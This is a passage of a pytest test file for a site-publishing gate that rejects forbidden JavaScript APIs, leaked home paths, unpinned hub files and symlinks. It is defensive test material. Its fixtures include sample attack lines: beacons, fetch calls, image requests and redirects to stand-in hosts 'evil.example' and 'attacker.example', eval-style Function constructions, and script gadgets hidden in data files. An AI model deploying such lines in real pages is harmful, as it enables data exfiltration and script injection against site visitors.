        (site / "assets/site.css").write_text(css)
    elif where == "svg style":
        (site / "assets/favicon.svg").write_text(SVG_ATTR.format(f"<style>{css}</style>"))
    else:
        (site / "assets/favicon.svg").write_text(SVG_ATTR.format(f"<style><![CDATA[{css}]]></style>"))
    with pytest.raises(ValueError, match="CSS"):
        gate(site)


def test_strip_css_comments():
    assert bps.strip_css_comments('a/* x */b"/*"c\\/*d*/') == 'ab"/*"c\\/*d*/'


@pytest.mark.parametrize("js", [
    "indexedDB.open('x').onsuccess = function(){};",
    "self.indexedDB.deleteDatabase('pagefind');",
    "caches.open('x').then(function(c){ return c.keys(); });",
    "cookieStore.set({name:'ks-theme', value:'dark', path:'/'});",
    "for (let i=0;i<40;i++) cookieStore.set({name:'k'+i, value:'x'.repeat(4000), path:'/'});",
    "navigator.storage.estimate();",
    "navigator.storage.getDirectory();",
    "new BroadcastChannel('ks').onmessage = e => {};",
    "new MessageChannel();",
    "new SharedWorker('assets/site.js');",
    "Reflect.construct(Worker, ['assets/site.js']);",
    "new WebSocket('wss://api.example.com/');",
    "new EventSource('/x');",
    "navigator.sendBeacon('/x', 'y');",
    "window.open('https://evil.example/');",
    "open('https://evil.example/');",
    "document.domain = 'github.io';",
    "document['domain'] = 'github.io';",
    "Function('alert(1)')();",
    "Reflect.construct(Function, ['alert(1)'])();",
    "(()=>{})['constructor']('alert(1)')();",
    "var s='alert(1)'; setTimeout(s);",
    "setInterval(code, 10);",
    "location = 'https://evil.example/';",
    "location.assign('https://evil.example/');",
    "location.href = 'https://evil.example/';",
    "top['location'] = 'https://evil.example/';",
    "opener.document.body.textContent = 'x';",
    "parent.postMessage;",
    "document.body.setHTMLUnsafe('<img src=x>');",
    "document.body.append(document.createRange().createContextualFragment('<b>x</b>'));",
    "new DOMParser().parseFromString('<b>x</b>','text/html');",
    "document.querySelector('iframe').srcdoc = 'x';",
    "var s=document.createElement('script'); s.src='x.json'; document.head.append(s);",
    "navigation.navigate('https://evil.example/');",
    "history.pushState(null, '', '/');",
    "new RTCPeerConnection({iceServers:[{urls:'stun:evil.example'}]});",
])
def test_js_storage_messaging_and_code_apis_fail(site, js):
    (site / "assets/site.js").write_text(js + "\n")
    with pytest.raises(ValueError, match="forbidden in served JavaScript|forbidden API"):
        gate(site)


@pytest.mark.parametrize("js", [
    "setTimeout(() => update(), 10); setTimeout(function () {}, 1); setInterval(async () => {}, 5);",
    "setTimeout(x => x, 1); el.href = `reports/${slug}/`; rect.top.toFixed(1);",
])
def test_js_rules_allow_ordinary_code(site, js):
    (site / "assets/site.js").write_text(js + "\n")
    gate(site)


@pytest.mark.parametrize("name, data", [
    ("reports/r/u.json", '{"p": "\\u002fUsers\\u002fsomeone\\u002fx"}\n'),
    ("reports/r/v.mp4", b"\x00\x00\x00\x18ftypisom" + b"\x00" * 64 + b"/Users/someone/clip.mov"),
    ("reports/r/p.png", b"\x89PNG\r\n\x1a\n" + b"tEXtsource\x00/home/someone/x.png"),
])
def test_encoded_and_binary_home_paths_fail(site, name, data):
    path = site / name
    path.write_bytes(data if isinstance(data, bytes) else data.encode())
    with pytest.raises(ValueError, match="/Users/ or /home/"):
        gate(site)


def test_html_entity_home_path_fails(site):
    (site / "index.html").write_text(page(body="<p>&#47;Users&#47;someone&#47;x</p>"))
    with pytest.raises(ValueError, match="/Users/ or /home/"):
        gate(site)


# The publication check: pinned hub files, recorded report files, nothing else.

def artifact(root):
    """Pins and report records that describe `root` exactly as it is now."""
    pins, records = {}, []
    for file in sorted(root.rglob("*")):
        rel = file.relative_to(root).as_posix()
        if not file.is_file() or rel in bps.GENERATED or rel in bps.ALLOWED_DOTFILES:
            continue
        digest = hashlib.sha256(file.read_bytes()).hexdigest()
        if rel.startswith("reports/"):
            records.append({"path": rel, "sha256": digest, "bytes": file.stat().st_size})
        else:
            pins[rel] = digest
    return pins, records


def test_accounted_site_passes_the_publication_check(site):
    bps.check_artifact(site, *reversed(artifact(site)))


GADGET = 'window.x = typeof localStorage; var u = "ht" + "tps:/" + "/attacker.example/?"; 0 && (location = u);\n'
COMPUTED = [
    "self['local\\x53torage'].setItem('ks-theme','dark');",
    "globalThis['local'+'Storage'].clear();",
    "navigator['send'+'Beacon']('https://evil.example', 'x');",
    "window['fe'+'tch']('https://evil.example');",
    "new Image().src = 'https://evil.example/p.png';",
]


@pytest.mark.parametrize("js", COMPUTED)
def test_edited_hub_script_fails_its_pin(site, js):
    pins, records = artifact(site)
    (site / "assets/site.js").write_text(js + "\n")
    gate(site)  # computed access is beyond a pattern scan; the pin is what stops it
    with pytest.raises(ValueError, match="assets/site.js: sha256 .* does not match its pin.*update the pin"):
        bps.check_artifact(site, records, pins)


@pytest.mark.parametrize("name", ["index.html", "assets/site.css", "assets/favicon.svg"])
def test_edited_hub_file_fails_its_pin(site, name):
    pins, records = artifact(site)
    (site / name).write_bytes((site / name).read_bytes() + b"\n")
    with pytest.raises(ValueError, match=f"{name}: sha256 .* does not match its pin"):
        bps.check_artifact(site, records, pins)


@pytest.mark.parametrize("name, data", [
    ("assets/extra.css", "body{}\n"),
    ("other.html", page()),
    ("reports/r/notes.md", GADGET),
    ("reports/r/data2.json", GADGET),
    ("reports/r/steps.jsonl", GADGET),
    ("reports/r/tool.py", "#!/usr/bin/env python3\n" + GADGET),
    ("reports/r/extra.css", "/*/ body{color:red} /*/\n" + GADGET),
    ("reports/r/poly.py", '1 // 1; """\nalert(document.domain)\n//"""\n'),
    ("reports/r/clip.mp4", b"//xxftyp\n" + GADGET.encode()),
])
def test_unaccounted_served_file_fails(site, name, data):
    """Files added outside the copy, including the data-file script gadgets (no nosniff on Pages)."""
    pins, records = artifact(site)
    (site / name).write_bytes(data if isinstance(data, bytes) else data.encode())
    with pytest.raises(ValueError, match=f"{name}: neither pinned hub content nor a report file"):
        bps.check_artifact(site, records, pins)


@pytest.mark.parametrize("name", ["reports/r/data.json", REPORT, "reports/r/v.mp4"])
def test_recorded_report_file_changed_after_the_copy_fails(site, name):
    pins, records = artifact(site)
    (site / name).write_bytes((site / name).read_bytes() + b"\n")
    with pytest.raises(ValueError, match=f"{name}: bytes differ from those recorded"):
        bps.check_artifact(site, records, pins)


def test_pinned_file_that_is_not_served_fails(site):
    pins, records = artifact(site)
    pins["assets/gone.css"] = "0" * 64
    with pytest.raises(ValueError, match="assets/gone.css: pinned .* but not served"):
        bps.check_artifact(site, records, pins)


def test_recorded_file_that_is_not_served_fails(site):
    pins, records = artifact(site)
    (site / "reports/r/data.json").unlink()
    with pytest.raises(ValueError, match="reports/r/data.json: recorded in provenance.json but not served"):
        bps.check_artifact(site, records, pins)


def test_generated_files_must_be_json(site):
    pins, records = artifact(site)
    (site / "project-data.json").write_text(GADGET)
    with pytest.raises(ValueError, match="project-data.json: file written by the build is not valid JSON"):
        bps.check_artifact(site, records, pins)


def test_symlink_in_output_fails_the_publication_check(site):
    pins, records = artifact(site)
    (site / "reports/r/l.json").symlink_to(site / "project-data.json")
    with pytest.raises(ValueError, match="not a regular file"):
        bps.check_artifact(site, records, pins)


def test_committed_pins_cover_exactly_the_hub_files():
    pins = bps.load_pins(REPO / bps.PINS_FILE)
    hub = {name: REPO / "docs" / name for name in bps.HUB_PAGES}
    hub.update({f"assets/{p.relative_to(REPO / 'docs/assets').as_posix()}": p
                for p in (REPO / "docs/assets").rglob("*") if p.is_file()})
    assert set(pins) == set(hub), "every file the build copies from docs/ needs a pin, and no other"
    for rel, path in hub.items():
        digest = hashlib.sha256(path.read_bytes()).hexdigest()
        assert pins[rel] == digest, f"{rel} changed to {digest}: review it, then update its pin in {bps.PINS_FILE}"


@pytest.mark.parametrize("pin", [{"../x": "0" * 64}, {"reports/r/x": "0" * 64}, {"a": "xyz"}, {"/a": "0" * 64}])
def test_bad_pins_are_rejected(tmp_path, pin):
    (tmp_path / "pins.json").write_text(json.dumps({"sha256": pin}))
    with pytest.raises(ValueError, match="bad pin"):
        bps.load_pins(tmp_path / "pins.json")


# Report files must be the blobs of the pinned research commit.

def research_repo(tmp_path):
    repo = tmp_path / "research"
    origin = repo / "evidence/study"
    origin.mkdir(parents=True)
    (origin / "index.html").write_text('<!doctype html><html><meta charset="utf-8"><title>r</title></html>\n')
    (origin / "data.json").write_text('{"ok": true}\n')
    output = tmp_path / "site"
    (output / "assets").mkdir(parents=True)
    return repo, origin, output


def test_untracked_file_in_the_report_source_fails(tmp_path):
    repo, origin, output = research_repo(tmp_path)
    commit = commit_all(repo)
    (origin / "gadget.py").write_text(GADGET)
    with pytest.raises(ValueError, match="gadget.py: not a regular file in the research commit"):
        bps.publish_report(origin, output / "reports/r", output, snapshot(repo, commit))


def test_edited_report_file_in_the_checkout_fails(tmp_path):
    repo, origin, output = research_repo(tmp_path)
    commit = commit_all(repo)
    (origin / "data.json").write_text('{"ok": true}\n' + GADGET)
    with pytest.raises(ValueError, match="data.json: bytes differ from the blob in the research commit"):
        bps.publish_report(origin, output / "reports/r", output, snapshot(repo, commit))


def test_checkout_time_conversion_fails(tmp_path):
    """A .gitattributes eol=crlf in the snapshot makes the checkout differ from the blobs."""
    repo, origin, output = research_repo(tmp_path)
    (repo / ".gitattributes").write_text("*.json text eol=crlf\n*.html text eol=crlf\n")
    commit = commit_all(repo)
    for file in origin.iterdir():
        file.unlink()
    git(repo, "checkout", "--", ".")
    assert b"\r\n" in (origin / "data.json").read_bytes()
    with pytest.raises(ValueError, match="bytes differ from the blob in the research commit"):
        bps.publish_report(origin, output / "reports/r", output, snapshot(repo, commit))


def test_report_file_missing_from_the_checkout_fails(tmp_path):
    repo, origin, output = research_repo(tmp_path)
    commit = commit_all(repo)
    (origin / "data.json").unlink()
    with pytest.raises(ValueError, match="missing from the checkout"):
        bps.publish_report(origin, output / "reports/r", output, snapshot(repo, commit))


def test_symlinked_report_directory_fails(tmp_path):
    repo, origin, output = research_repo(tmp_path)
    outside = tmp_path / "outside_report"
    outside.mkdir()
    (outside / "index.html").write_text('<!doctype html><html><meta charset="utf-8"></html>\n')
    (repo / "evidence/linked").symlink_to(outside, target_is_directory=True)
    commit = commit_all(repo)
    with pytest.raises(ValueError, match="must not contain symlinks"):
        bps.publish_report(repo / "evidence/linked", output / "reports/l", output,
                           snapshot(repo, commit, "evidence/linked"))
    with pytest.raises(ValueError, match="passes a symlink"):
        bps.report_origin(repo, "linked", "evidence")


def test_symlinked_parent_directory_fails(tmp_path):
    repo, origin, output = research_repo(tmp_path)
    real = tmp_path / "elsewhere"
    (real / "study").mkdir(parents=True)
    (real / "study/index.html").write_text("x\n")
    (repo / "alias").symlink_to(real, target_is_directory=True)
    with pytest.raises(ValueError, match="passes a symlink"):
        bps.report_origin(repo, "study", "alias")


def test_symlink_inside_a_report_fails_even_if_committed(tmp_path):
    repo, origin, output = research_repo(tmp_path)
    (origin / "link.json").symlink_to("data.json")
    commit = commit_all(repo)
    with pytest.raises(ValueError, match="must not contain symlinks"):
        bps.publish_report(origin, output / "reports/r", output, snapshot(repo, commit))
